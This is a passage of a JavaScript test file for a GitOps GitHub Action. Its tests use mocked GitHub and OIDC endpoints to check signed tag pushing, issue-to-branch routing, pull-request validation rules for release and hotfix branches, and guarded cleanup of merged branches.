    "eggysh-hot[bot]",
    "eggysh-stg[bot]",
    "eggysh-dev[bot]",
    "eggysh-local[bot]",
  ]) {
    assert.equal(devActors.has(bot), true, `expected ${bot} to remain trusted`);
  }
});

test("resolveEggyDocsOrigin and buildEggyDocsUrl map all 4 broker stages to docs.eggy.sh environments", async () => {
  const { EGGY_DOCS_DOMAINS, resolveEggyDocsOrigin, buildEggyDocsUrl } = await import("../action/oidc.mjs");
  assert.deepEqual(EGGY_DOCS_DOMAINS, {
    production: "docs.eggy.sh",
    staging: "docs-stg.eggy.sh",
    hotfix: "docs-hot.eggy.sh",
    development: "docs-dev.eggy.sh",
  });
  assert.equal(resolveEggyDocsOrigin("https://api.eggy.sh"), "https://docs.eggy.sh");
  assert.equal(resolveEggyDocsOrigin("https://api-stg.eggy.sh"), "https://docs-stg.eggy.sh");
  assert.equal(resolveEggyDocsOrigin("https://api-hot.eggy.sh"), "https://docs-hot.eggy.sh");
  assert.equal(resolveEggyDocsOrigin("https://api-dev.eggy.sh"), "https://docs-dev.eggy.sh");
  assert.equal(resolveEggyDocsOrigin("http://localhost:3001"), "http://localhost:3002");
  assert.equal(
    buildEggyDocsUrl("/cli/deps#promote", "https://api-stg.eggy.sh"),
    "https://docs-stg.eggy.sh/cli/deps#promote"
  );
  assert.equal(buildEggyDocsUrl("/guides/gitops", "https://api.eggy.sh"), "https://docs.eggy.sh/guides/gitops");
});

test("gitops action supports pure Node 24 SSHSIG Smart-HTTP tag push, floating tag upgrade, and OIDC /api/tag-sign", async () => {
  const { generateKeyPairSync } = await import("node:crypto");
  const { resolveTagSignerConfig } = await import("../action/cloud-tag-signer.mjs");
  const { createGitHubClient } = await import("../action/github.mjs");
  const { requestCloudSignedTagsViaOidc } = await import("../action/oidc.mjs");

  const { privateKey } = generateKeyPairSync("ed25519");
  const pkcs8B64 = Buffer.from(
    privateKey.export({ format: "pem", type: "pkcs8" }).toString(),
    "utf8"
  ).toString("base64");
  const tagSigner = resolveTagSignerConfig({
    sshSigningKey: pkcs8B64,
    taggerName: "Eggy Bot",
    taggerEmail: "tagger@eggy.example",
  });
  assert.ok(tagSigner);

  const commitSha = "c".repeat(40);
  const receivePackUrls = [];
  const origFetch = globalThis.fetch;
  globalThis.fetch = async (input, init = {}) => {
    const url = String(input);
    const method = (init.method || "GET").toUpperCase();
    if (url.includes("/git/ref/tags/v0.1.3")) {
      return new Response(JSON.stringify({ message: "Not Found" }), { status: 404 });
    }
    if (url.includes("/git/ref/tags/v0")) {
      // Simulate existing lightweight floating tag `v0` pointing to commitSha -> must upgrade to signed annotated tag!
      return new Response(
        JSON.stringify({ ref: "refs/tags/v0", object: { type: "commit", sha: commitSha } }),
        { status: 200 }
      );
    }
    if (url.includes("/info/refs?service=git-receive-pack")) {
      const refLine = `${commitSha} refs/tags/v0\n`;
      const pkt = `${(refLine.length + 4).toString(16).padStart(4, "0")}${refLine}`;
      return new Response(`001f# service=git-receive-pack\n0000${pkt}0000`, { status: 200 });
    }
    if (url.endsWith("/git-receive-pack")) {
      receivePackUrls.push(url);
      const head = Buffer.from(init.body).subarray(0, 180).toString("utf8");
      const m = /refs\/tags\/([^\0\s]+)/.exec(head);
      const target = m ? `refs/tags/${m[1]}` : "refs/tags/v0.1.3";
      const okLine = `ok ${target}\n`;
      const okPkt = `${(okLine.length + 4).toString(16).padStart(4, "0")}${okLine}`;
      return new Response(`000eunpack ok\n${okPkt}0000`, { status: 200 });
    }
    if (url.includes("/git/tags/")) {
      return new Response(JSON.stringify({ verification: { verified: true } }), { status: 200 });
    }
    if (url.startsWith("https://token.actions.githubusercontent.com/")) {
      return new Response(JSON.stringify({ value: "aaa.bbb.ccc" }), { status: 200 });
    }
    if (url === "https://api.eggy.sh/api/tag-sign" && method === "POST") {
      const parsed = JSON.parse(String(init.body));
      assert.equal(parsed.tag, "v0.1.3");
      assert.deepEqual(parsed.floating_tags, ["v0", "v0.1"]);
      return new Response(
        JSON.stringify({
          repository: "eggysh/gitops",
          tag: "v0.1.3",
          tag_sha: "e".repeat(40),
          commit_sha: commitSha,
          verified: true,
          floating_tags: [
            { tag: "v0", status: "updated" },
            { tag: "v0.1", status: "updated" },
          ],
        }),
        { status: 200 }
      );
    }
    return new Response(JSON.stringify({}), { status: 200 });
  };

  try {
    const gh = createGitHubClient({
      token: "ghs_test_token_1234567890abcdef",
      repository: "eggysh/gitops",
      apiUrl: "https://api.github.com",
      serverUrl: "https://github.com",
      timeoutMs: 15_000,
      tagSigner,
    });
    const rel = await gh.createSignedReleaseTag("v0.1.3", commitSha, "Release v0.1.3");
    assert.notEqual(rel.tagSha, commitSha);
    assert.equal(rel.verified, true);
    const fl = await gh.syncFloatingTag("v0", commitSha, "v0.1.3");
    assert.equal(fl, "updated");
    assert.equal(receivePackUrls.length, 2, "Must push both annotated release tag and upgraded floating tag");

    const oidcRes = await requestCloudSignedTagsViaOidc({
      brokerUrl: "https://api.eggy.sh",
      tag: "v0.1.3",
      commitSha,
      message: "Release v0.1.3",
      floatingTags: ["v0", "v0.1"],
      env: {
        ACTIONS_ID_TOKEN_REQUEST_URL: "https://token.actions.githubusercontent.com/oidc",
        ACTIONS_ID_TOKEN_REQUEST_TOKEN: "oidc-req-token",
      },
    });
    assert.ok(oidcRes);
    assert.equal(oidcRes.tagSha, "e".repeat(40));
    assert.equal(oidcRes.verified, true);
    assert.equal(oidcRes.floatingTags.length, 2);
  } finally {
    globalThis.fetch = origFetch;
  }
});

test("Strict Eggy SOP: runIssueMode routes non-fix and fix!: tasks to dev even with release/hotfix eggy-task-base marker", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runIssueMode } = await import("../action/handlers.mjs");

  const cfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      releaseBranch: "release/v*",
      hotfixBranch: "hotfix/v*",
    })
  );

  const DEV_SHA = "d".repeat(40);
  const REL_SHA = "e".repeat(40);
  const HF_SHA = "f".repeat(40);

  const runCase = async ({ number, title, body }) => {
    const created = [];
    const comments = [];
    const gh = {
      repository: "mnrendra/demo",
      owner: "mnrendra",
      repo: "demo",
      repoWebUrl: "https://github.com/mnrendra/demo",
      rest: async (path, init = {}) => {
        const method = (init.method || "GET").toUpperCase();
        if (method === "GET" && path === "/repos/mnrendra/demo/git/ref/heads/dev") {
          return { ok: true, status: 200, data: { object: { sha: DEV_SHA } } };
        }
        if (method === "GET" && path === "/repos/mnrendra/demo/git/ref/heads/release/v0.2.0") {
          return { ok: true, status: 200, data: { object: { sha: REL_SHA } } };
        }
        if (method === "GET" && path === "/repos/mnrendra/demo/git/ref/heads/hotfix/v0.2.1") {
          return { ok: true, status: 200, data: { object: { sha: HF_SHA } } };
        }
        if (method === "GET" && path.includes("/git/ref/heads/")) {
          return { ok: false, status: 404, data: {} };
        }
        if (method === "POST" && path === "/repos/mnrendra/demo/git/refs") {
          created.push(init.body);
          return { ok: true, status: 201, data: init.body };
        }
        return { ok: true, status: 200, data: [] };
      },
      graphql: async () => ({ ok: false, status: 200, data: {} }),
      findCommentWithMarker: async () => null,
      upsertBotComment: async (_num, _marker, commentBody) => {
        comments.push(commentBody);
        return { ok: true, status: 200 };
      },
      listAllTags: async () => [],
    };

    await runIssueMode(
      gh,
      {
        action: "opened",
        repository: { node_id: "" },
        issue: {
          number,
          node_id: "",
          title,
          body,
          author_association: "OWNER",
          user: { login: "mnrendra", type: "User" },
        },
      },
      cfg
    );
    return { created, comments };
  };

  // 1. feat: with release/v0.2.0 marker -> always branches from dev
  const featRel = await runCase({
    number: 101,
    title: "feat: add widget",
    body: "<!-- eggy-task-base: release/v0.2.0 -->\nNew feature request",
  });
  assert.deepEqual(featRel.created, [{ ref: "refs/heads/feat/add-widget", sha: DEV_SHA }]);
  assert.match(featRel.comments[0], /from `dev`/);

  // 2. chore: with hotfix/v0.2.1 marker -> always branches from dev
  const choreHf = await runCase({
    number: 102,
    title: "chore: bump deps",
    body: "<!-- eggy-task-base: hotfix/v0.2.1 -->\nMaintenance task",
  });
  assert.deepEqual(choreHf.created, [{ ref: "refs/heads/chore/bump-deps", sha: DEV_SHA }]);
  assert.match(choreHf.comments[0], /from `dev`/);

  // 3. fix!: (breaking) with release/v0.2.0 and hotfix/v0.2.1 markers -> always branches from dev
  const breakingRel = await runCase({
    number: 103,
    title: "fix!: breaking auth fix",
    body: "<!-- eggy-task-base: release/v0.2.0 -->\nBreaking fix",
  });
  assert.deepEqual(breakingRel.created, [
    { ref: "refs/heads/fix-breaking/breaking-auth-fix", sha: DEV_SHA },
  ]);
  const breakingHf = await runCase({
    number: 104,
    title: "fix(api)!: drop legacy token",
    body: "<!-- eggy-task-base: hotfix/v0.2.1 -->\nBreaking scoped fix",
  });
  assert.deepEqual(breakingHf.created, [
    { ref: "refs/heads/fix-breaking/api/drop-legacy-token", sha: DEV_SHA },
  ]);

  // 4. Non-breaking fix: honors release/v0.2.0 and hotfix/v0.2.1 markers
  const validFixRel = await runCase({
    number: 105,
    title: "fix: patch staging crash",
    body: "<!-- eggy-task-base: release/v0.2.0 -->\nUAT bug fix",
  });
  assert.deepEqual(validFixRel.created, [{ ref: "refs/heads/fix/patch-staging-crash", sha: REL_SHA }]);
  assert.match(validFixRel.comments[0], /from `release\/v0\.2\.0`/);

  const validFixHf = await runCase({
    number: 106,
    title: "fix: patch prod crash",
    body: "<!-- eggy-task-base: hotfix/v0.2.1 -->\nUrgent prod hotfix",
  });
  assert.deepEqual(validFixHf.created, [{ ref: "refs/heads/fix/patch-prod-crash", sha: HF_SHA }]);
  assert.match(validFixHf.comments[0], /from `hotfix\/v0\.2\.1`/);
});

test("Strict Eggy SOP: runPrValidateMode enforces fix/*-only same-repo rules on release/v* and hotfix/v* and rejects malformed staging targets", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");

  // Attempt to widen hotfixAllowedPrefixes and branchMatrix in eggy.json — must be hard-clamped to fix/* only!
  const cfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      releaseBranch: "release/v*",
      hotfixBranch: "hotfix/v*",
      hotfixAllowedPrefixes: "fix/,feat/,chore/",
      branchMatrix: {
        "release/v0.2.0": {
          kind: "integration",
          allowedPrefixes: ["fix/", "feat/", "chore/", "docs/", "fix-breaking/"],
          allowedBots: ["dependabot[bot]:dependabot/"],
        },
        "hotfix/v0.2.1": {
          kind: "hotfix",
          allowedPrefixes: ["fix/", "feat/", "chore/", "docs/", "fix-breaking/"],
          allowedBots: ["dependabot[bot]:dependabot/"],
        },
        "release/foo": {
          kind: "integration",
          allowedPrefixes: ["fix/", "feat/"],
        },
        "hotfix/0.2.1": {
          kind: "hotfix",
          allowedPrefixes: ["fix/"],
        },
      },
    })
  );

  const makeValidateGh = (issueTitle) => ({
    repository: "mnrendra/demo",
    rest: async (path) => {
      if (path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: [] };
      }
      if (/\/pulls\/\d+\/commits/.test(path)) {
        return {
          ok: true,
          status: 200,
          data: [{ sha: "a".repeat(40), commit: { message: issueTitle }, parents: [{}] }],
        };
      }
      if (/\/pulls\/\d+$/.test(path)) {
        return { ok: true, status: 200, data: { body: "Closes #50" } };
      }
      if (path.endsWith("/issues/50")) {
        return {
          ok: true,
          status: 200,
          data: {
            number: 50,
            title: issueTitle,
            state: "open",
            author_association: "OWNER",
          },
        };
      }
      return { ok: true, status: 200, data: [] };
    },
    graphql: async () => ({ ok: true, status: 200, data: {} }),
    findCommentWithMarker: async () => null,
    upsertBotComment: async () => ({ ok: true, status: 200 }),
    listAllTags: async () => [],
  });

  for (const targetBase of ["release/v0.2.0", "hotfix/v0.2.1"]) {
    // Valid same-repo non-breaking fix/* passes
    await runPrValidateMode(
      makeValidateGh("fix: valid patch"),
      {
        action: "opened",
        pull_request: {
          number: 51,
          node_id: "PR_51",
          title: "fix: valid patch",
          body: "Closes #50",
          state: "open",
          draft: false,
          base: { ref: targetBase, repo: { full_name: "mnrendra/demo" } },
          head: { ref: "fix/valid-patch", sha: "a".repeat(40), repo: { full_name: "mnrendra/demo" } },
          user: { login: "mnrendra", type: "User" },
        },
      },
      cfg
    );

    // Rejects feat/*, chore/*, docs/*, fix-breaking/*
    for (const [badTitle, badHead] of [
      ["feat: sneak feature", "feat/sneak-feature"],
      ["chore: sneak chore", "chore/sneak-chore"],
      ["docs: sneak docs", "docs/sneak-docs"],
      ["fix!: breaking patch", "fix-breaking/breaking-patch"],
    ]) {
      await assert.rejects(
        runPrValidateMode(
          makeValidateGh(badTitle),
          {
            action: "opened",
            pull_request: {
              number: 52,
              node_id: "PR_52",
              title: badTitle,
              body: "Closes #50",
              state: "open",
              draft: false,
              base: { ref: targetBase, repo: { full_name: "mnrendra/demo" } },
              head: { ref: badHead, sha: "b".repeat(40), repo: { full_name: "mnrendra/demo" } },
              user: { login: "mnrendra", type: "User" },
            },
          },
          cfg
        ),
        new RegExp(`only accepts Pull Requests from 'fix/\\*'|must not introduce breaking changes`)
      );
    }

    // Rejects fork fix/* PR targeting release/v* or hotfix/v*
    await assert.rejects(
      runPrValidateMode(
        makeValidateGh("fix: fork patch"),
        {
          action: "opened",
          pull_request: {
            number: 53,
            node_id: "PR_53",
            title: "fix: fork patch",
            body: "Closes #50",
            state: "open",
            draft: false,
            base: { ref: targetBase, repo: { full_name: "mnrendra/demo" } },
            head: { ref: "fix/fork-patch", sha: "c".repeat(40), repo: { full_name: "forker/demo" } },
            user: { login: "forker", type: "User" },
          },
        },
        cfg
      ),
      /from fork/
    );

    // Rejects dependabot/* targeting release/v* or hotfix/v*
    await assert.rejects(
      runPrValidateMode(
        makeValidateGh("chore(deps): bump zod from 3.23.0 to 3.23.8"),
        {
          action: "opened",
          pull_request: {
            number: 54,
            node_id: "PR_54",
            title: "chore(deps): bump zod from 3.23.0 to 3.23.8",
            body: "",
            state: "open",
            draft: false,
            base: { ref: targetBase, repo: { full_name: "mnrendra/demo" } },
            head: {
              ref: "dependabot/npm_and_yarn/zod-3.23.8",
              sha: "d".repeat(40),
              repo: { full_name: "mnrendra/demo" },
            },
            user: { login: "dependabot[bot]", type: "Bot" },
          },
        },
        cfg
      ),
      /is not permitted to target/
    );
  }

  // Rejects malformed release/foo and hotfix/0.2.1 (even when listed in branchMatrix!)
  for (const malformedBase of ["release/foo", "release/0.2.0", "hotfix/foo", "hotfix/0.2.1"]) {
    await assert.rejects(
      runPrValidateMode(
        makeValidateGh("fix: valid patch"),
        {
          action: "opened",
          pull_request: {
            number: 55,
            node_id: "PR_55",
            title: "fix: valid patch",
            body: "Closes #50",
            state: "open",
            draft: false,
            base: { ref: malformedBase, repo: { full_name: "mnrendra/demo" } },
            head: { ref: "fix/valid-patch", sha: "e".repeat(40), repo: { full_name: "mnrendra/demo" } },
            user: { login: "mnrendra", type: "User" },
          },
        },
        cfg
      ),
      /Pull Requests may only target/
    );
  }
});

test("runPrCloseMode closes linked Issue via exact-title fallback and deletes merged work branch without deleting standing/protected branches", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { runPrCloseMode } = await import("../action/handlers.mjs");

  const cfg = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      releaseBranch: "release/v*",
      hotfixBranch: "hotfix/v*",
      dependabotMode: "branch-pool",
      dependabotPoolBranch: "chore/dependabot",
    })
  );

  const closedIssues = [];
  const deletedRefs = [];
  const gh = {
    repository: "mnrendra/demo",
    rest: async (path, init = {}) => {
      const method = (init.method || "GET").toUpperCase();
      if (method === "GET" && path.startsWith("/repos/mnrendra/demo/issues?state=open")) {
        return {
          ok: true,
          status: 200,
          data: [
            {
              number: 77,
              title: "fix: handle race condition",
              state: "open",
              author_association: "OWNER",
            },
            {
              number: 78,
              title: "chore: dependabot",
              state: "open",
              author_association: "OWNER",
            },
          ],
        };
      }
      if (method === "PATCH" && path.startsWith("/repos/mnrendra/demo/issues/")) {
        closedIssues.push({ path, body: init.body });
        return { ok: true, status: 200, data: {} };
      }
      if (method === "DELETE" && path.startsWith("/repos/mnrendra/demo/git/refs/heads/")) {
        deletedRefs.push(path);
        // Simulate 422 when ref was already auto-deleted on second test to ensure 404/422 are ignored
        if (path.endsWith("feat/already-deleted")) {
          return { ok: false, status: 422, data: { message: "Reference does not exist" } };
        }
        return { ok: true, status: 204, data: null };
      }
      if (method === "GET" && path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: [] };
      }
      return { ok: true, status: 200, data: {} };
    },
    graphql: async () => ({ ok: true, status: 200, data: {} }),
    findCommentWithMarker: async () => null,
    upsertBotComment: async () => ({ ok: true, status: 200 }),
    listAllTags: async () => [],
  };

  // 1. Merged work PR with empty body -> closes Issue #77 via exact-title fallback & deletes fix/handle-race-condition
  await runPrCloseMode(
    gh,
    {
      action: "closed",
      pull_request: {
        number: 80,
        merged: true,
        title: "  fix: handle race condition  ",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: {
          ref: "fix/handle-race-condition",
          repo: { full_name: "mnrendra/demo", fork: false },
        },
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfg
  );
  assert.deepEqual(closedIssues, [
    {
      path: "/repos/mnrendra/demo/issues/77",
      body: { state: "closed", state_reason: "completed" },
    },
  ]);
  assert.deepEqual(deletedRefs, ["/repos/mnrendra/demo/git/refs/heads/fix/handle-race-condition"]);

  // 2. 422/404 on remote branch deletion is ignored non-fatally
  await runPrCloseMode(
    gh,
    {
      action: "closed",
      pull_request: {
        number: 81,
        merged: true,
        title: "feat: already deleted",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: {
          ref: "feat/already-deleted",
          repo: { full_name: "mnrendra/demo", fork: false },
        },
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfg
  );
  assert.equal(
    deletedRefs.includes("/repos/mnrendra/demo/git/refs/heads/feat/already-deleted"),
    true
  );

  // 3. Standing & staging branches (main, dev, chore/dependabot, release/v0.2.0, hotfix/v0.2.1) and fork PRs are NEVER deleted by runPrCloseMode
  const beforeProtectedCount = deletedRefs.length;
  for (const protectedHead of [
    "main",
    "dev",
    "chore/dependabot",
    "release/v0.2.0",
    "hotfix/v0.2.1",
  ]) {
    await runPrCloseMode(
      gh,
      {
        action: "closed",
        pull_request: {
          number: 82,
          merged: true,
          title: protectedHead === "chore/dependabot" ? "chore: dependabot" : "chore: sync main",
          body: "",
          base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
          head: {
            ref: protectedHead,
            repo: { full_name: "mnrendra/demo", fork: false },
          },
          user: { login: "mnrendra", type: "User" },
        },
      },
      cfg
    );
  }
  await runPrCloseMode(
    gh,
    {
      action: "closed",
      pull_request: {
        number: 83,
        merged: true,
        title: "fix: fork contribution",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: {
          ref: "fix/fork-contribution",
          repo: { full_name: "forker/demo", fork: true },
        },
        user: { login: "forker", type: "User" },
      },
    },
    cfg
  );
  assert.equal(
    deletedRefs.length,
    beforeProtectedCount,
    "runPrCloseMode must never delete main, dev, chore/dependabot, release/*, hotfix/*, or fork branches"
  );
  // 4. Hardened cleanup guards: skip configured standing devAllowedSources ('qa'), skip when head SHA moved or open PR exists,
  // and skip ambiguous exact-title auto-close (natural numeric suffix like '-2' or truncated 10-page search).
  const cfgWithQa = resolveRepoEggyConfig(
    JSON.stringify({
      mainBranch: "main",
      devBranch: "dev",
      releaseBranch: "release/v*",
      hotfixBranch: "hotfix/v*",
      devAllowedSources: ["main", "qa"],
      dependabotMode: "branch-pool",
      dependabotPoolBranch: "chore/dependabot",
    })
  );
  const guardedDeleted = [];
  const guardedClosed = [];
  const guardedGh = {
    repository: "mnrendra/demo",
    rest: async (path, init = {}) => {
      const method = (init.method || "GET").toUpperCase();
      if (method === "GET" && path.startsWith("/repos/mnrendra/demo/issues?state=open")) {
        if (path.includes("page=10")) {
          return { ok: true, status: 200, data: Array.from({ length: 100 }, (_, i) => ({ number: 900 + i, title: "chore: filler", state: "open", author_association: "OWNER" })) };
        }
        return {
          ok: true,
          status: 200,
          data: [
            { number: 2, title: "fix: support http 2", state: "open", author_association: "OWNER" },
            { number: 77, title: "fix: support http 2", state: "open", author_association: "OWNER" },
          ],
        };
      }
      if (method === "GET" && path === "/repos/mnrendra/demo/git/ref/heads/fix/moved-sha") {
        return { ok: true, status: 200, data: { object: { sha: "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb" } } };
      }
      if (method === "GET" && path === "/repos/mnrendra/demo/git/ref/heads/fix/open-pr") {
        return { ok: true, status: 200, data: { object: { sha: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" } } };
      }
      if (method === "GET" && path.includes("/pulls?state=open&head=mnrendra%3Afix%2Fopen-pr")) {
        return { ok: true, status: 200, data: [{ number: 99 }] };
      }
      if (method === "GET" && path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: [] };
      }
      if (method === "PATCH" && path.startsWith("/repos/mnrendra/demo/issues/")) {
        guardedClosed.push(path);
        return { ok: true, status: 200, data: {} };
      }
      if (method === "DELETE" && path.startsWith("/repos/mnrendra/demo/git/refs/heads/")) {
        guardedDeleted.push(path);
        return { ok: true, status: 204, data: null };
      }
      return { ok: true, status: 200, data: {} };
    },
    graphql: async () => ({ ok: true, status: 200, data: {} }),
    findCommentWithMarker: async () => null,
    upsertBotComment: async () => ({ ok: true, status: 200 }),
    listAllTags: async () => [],
  };

  // Standing configured source 'qa' is preserved
  await runPrCloseMode(
    guardedGh,
    {
      action: "closed",
      pull_request: {
        number: 90,
        merged: true,
        title: "chore: promote qa",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "qa", sha: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", repo: { full_name: "mnrendra/demo", fork: false } },
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfgWithQa
  );
  // Head SHA moved after merge -> do not delete
  await runPrCloseMode(
    guardedGh,
    {
      action: "closed",
      pull_request: {
        number: 91,
        merged: true,
        title: "fix: support http 2",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "fix/moved-sha", sha: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", repo: { full_name: "mnrendra/demo", fork: false } },
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfgWithQa
  );
  // Open PR still targets/uses branch -> do not delete; duplicate exact-title 'fix: support http 2' with -2 suffix does NOT close #2
  await runPrCloseMode(
    guardedGh,
    {
      action: "closed",
      pull_request: {
        number: 92,
        merged: true,
        title: "fix: support http 2",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "fix/support-http-2", sha: "cccccccccccccccccccccccccccccccccccccccc", repo: { full_name: "mnrendra/demo", fork: false } },
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfgWithQa
  );
  await runPrCloseMode(
    guardedGh,
    {
      action: "closed",
      pull_request: {
        number: 93,
        merged: true,
        title: "fix: open pr branch",
        body: "",
        base: { ref: "dev", repo: { full_name: "mnrendra/demo" } },
        head: { ref: "fix/open-pr", sha: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", repo: { full_name: "mnrendra/demo", fork: false } },
        user: { login: "mnrendra", type: "User" },
      },
    },
    cfgWithQa
  );
  assert.deepEqual(guardedDeleted, [], "must not delete standing devAllowedSources, moved-SHA refs, or branches with open PRs");
  assert.deepEqual(guardedClosed, [], "must not auto-close ambiguous exact-title issues even when headRef ends with -2");
});

test("Tier-3 Zero-Sync-Commit in @eggysh/gitops: bot sync validation, idempotent provisioner, and linear /sync-dev promotion", async () => {
  const {
    validatePullRequest,
    encodeTier3SyncMetaComment,
    resolveRepoEggyConfig,
  } = await import("../action/gitops.mjs");
  const {
    ensureTier3SyncBranchIssueAndPr,
    promoteSyncBranchLinearlyOntoDev,
  } = await import("../action/handlers.mjs");

  // 1. Eggy stage bots and github-actions[bot] pass validatePullRequest on same-repo chore/sync-main-* with 1:1 Issue
  for (const botLogin of ["eggysh[bot]", "github-actions[bot]"]) {
    const res = validatePullRequest({
      prTitle: "chore: sync main v0.2.0",
      prBody: "issues:\n- chore: sync main v0.2.0 (#77)",
      baseRef: "dev",
      headRef: "chore/sync-main-v0-2-0",
      isSameRepo: true,
      authorLogin: botLogin,
      authorType: "Bot",
      linkedIssues: [{ number: 77, title: "chore: sync main v0.2.0", state: "open", isPullRequest: false }],
    });
    assert.equal(res.ok, true, `${botLogin} must pass on chore/sync-main-v0-2-0: ${res.errors.join("; ")}`);
  }

  // 2. Idempotent provisioner creates exactly 1 Issue, 1 chore/sync-main-v0-2-0 branch, and 1 Draft PR
  const MAIN_SHA = "1".repeat(40);
  const MAIN_TREE = "a".repeat(40);
  const BASE_DEV_SHA = "2".repeat(40);
  const HEAD_SHA = "4".repeat(40);
  const HEAD_TREE = "b".repeat(40);
  const MINTED_1 = "5".repeat(40);

  let issuesCreated = 0;
  let refsCreated = 0;
  let prsCreated = 0;
  const provRest = async (path, init) => {
    const m = init?.method || "GET";
    if (m === "GET" && path.includes("/pulls?state=open")) {
      return {
        ok: true,
        status: 200,
        data: prsCreated > 0 ? [{ number: 60, head: { ref: "chore/sync-main-v0-2-0", repo: { full_name: "eggysh/demo" } } }] : [],
      };
    }
    if (m === "GET" && path.includes("/issues?state=open")) {
      return { ok: true, status: 200, data: issuesCreated > 0 ? [{ number: 77, title: "chore: sync main v0.2.0" }] : [] };
    }
    if (m === "POST" && path.endsWith("/issues")) {
      issuesCreated += 1;
      return { ok: true, status: 201, data: { number: 77 } };
    }
    if (m === "GET" && path.includes("/git/ref/heads/chore/sync-main-v0-2-0")) {
      return refsCreated > 0 ? { ok: true, status: 200, data: { object: { sha: MAIN_SHA } } } : { ok: false, status: 404, data: null };
    }
    if (m === "POST" && path.endsWith("/git/refs")) {
      refsCreated += 1;
      return { ok: true, status: 201, data: {} };
    }
    if (m === "POST" && path.endsWith("/pulls")) {
      prsCreated += 1;
      return { ok: true, status: 201, data: { number: 60 } };
    }
    return { ok: true, status: 200, data: {} };
  };

  const r1 = await ensureTier3SyncBranchIssueAndPr({
    repository: "eggysh/demo",
    rest: provRest,
    mainBranch: "main",
    devBranch: "dev",
    mainSha: MAIN_SHA,
    tag: "v0.2.0",
    conflictCommitSha: BASE_DEV_SHA,
    baseDevSha: BASE_DEV_SHA,
  });
  const r2 = await ensureTier3SyncBranchIssueAndPr({
    repository: "eggysh/demo",
    rest: provRest,
    mainBranch: "main",
    devBranch: "dev",
    mainSha: MAIN_SHA,
    tag: "v0.2.0",
    conflictCommitSha: BASE_DEV_SHA,
    baseDevSha: BASE_DEV_SHA,
  });
  assert.equal(r1.prNumber, 60);
  assert.equal(r2.prNumber, 60);
  assert.equal(issuesCreated, 1);
  assert.equal(refsCreated, 1);
  assert.equal(prsCreated, 1);

  // 3. Linear promotion handles 1-parent CLI replay, 2-parent Web UI resolution, 0-diff alignment, and atomic beforeOid CAS rejection on concurrent push
  const CONCURRENT_DEV_SHA = "9".repeat(40);
  const cfg = resolveRepoEggyConfig(JSON.stringify({ mainBranch: "main", devBranch: "dev", dependabotMode: "branch-pool" }));
  const runPromotionCase = async (mode) => {
    const patchOrder = [];
    const mintedMsgs = [];
    let closed77 = false;
    let deletedSync = false;
    let devSha = BASE_DEV_SHA;
    let prHead = HEAD_SHA;
    const gh = {
      repository: "eggysh/demo",
      rest: async (path, init) => {
        const m = init?.method || "GET";
        if (m === "GET" && path === "/repos/eggysh/demo") {
          return { ok: true, status: 200, data: { node_id: "R_demo" } };
        }
        if (m === "GET" && path.endsWith("/git/ref/heads/main")) return { ok: true, status: 200, data: { object: { sha: MAIN_SHA } } };
        if (m === "GET" && path.endsWith("/git/ref/heads/dev")) return { ok: true, status: 200, data: { object: { sha: devSha } } };
        if (m === "GET" && path.endsWith("/git/ref/heads/chore/dependabot")) return { ok: true, status: 200, data: { object: { sha: BASE_DEV_SHA } } };
        if (m === "GET" && path.includes(`/compare/${MAIN_SHA}...${HEAD_SHA}`)) {
          return {
            ok: true,
            status: 200,
            data: {
              behind_by: 0,
              commits:
                mode === "webui-2p"
                  ? [{ sha: HEAD_SHA, parents: [{ sha: MAIN_SHA }, { sha: BASE_DEV_SHA }], commit: { message: "Merge branch 'dev'", tree: { sha: HEAD_TREE } } }]
                  : [{ sha: HEAD_SHA, parents: [{ sha: MAIN_SHA }], commit: { message: "feat: docs ui (#95)\n\nCloses #90", tree: { sha: mode === "zero-diff" ? MAIN_TREE : HEAD_TREE } } }],
            },
          };
        }
        if (m === "GET" && path.includes(`/compare/${MAIN_SHA}...${BASE_DEV_SHA}`)) {
          return { ok: true, status: 200, data: { commits: [{ sha: BASE_DEV_SHA, parents: [{}], commit: { message: "feat: docs ui (#95)\n\nCloses #90" } }] } };
        }
        if (m === "GET" && path.includes("/compare/chore%2Fdependabot...")) return { ok: true, status: 200, data: { ahead_by: 1, behind_by: 0 } };
        if (m === "GET" && path.endsWith(`/git/commits/${MAIN_SHA}`)) return { ok: true, status: 200, data: { tree: { sha: MAIN_TREE } } };
        if (m === "GET" && path.endsWith(`/git/commits/${HEAD_SHA}`)) return { ok: true, status: 200, data: { tree: { sha: mode === "zero-diff" ? MAIN_TREE : HEAD_TREE } } };
        if (m === "POST" && path.endsWith("/git/commits")) {
          mintedMsgs.push(init.body.message);
          return { ok: true, status: 201, data: { sha: MINTED_1 } };
        }
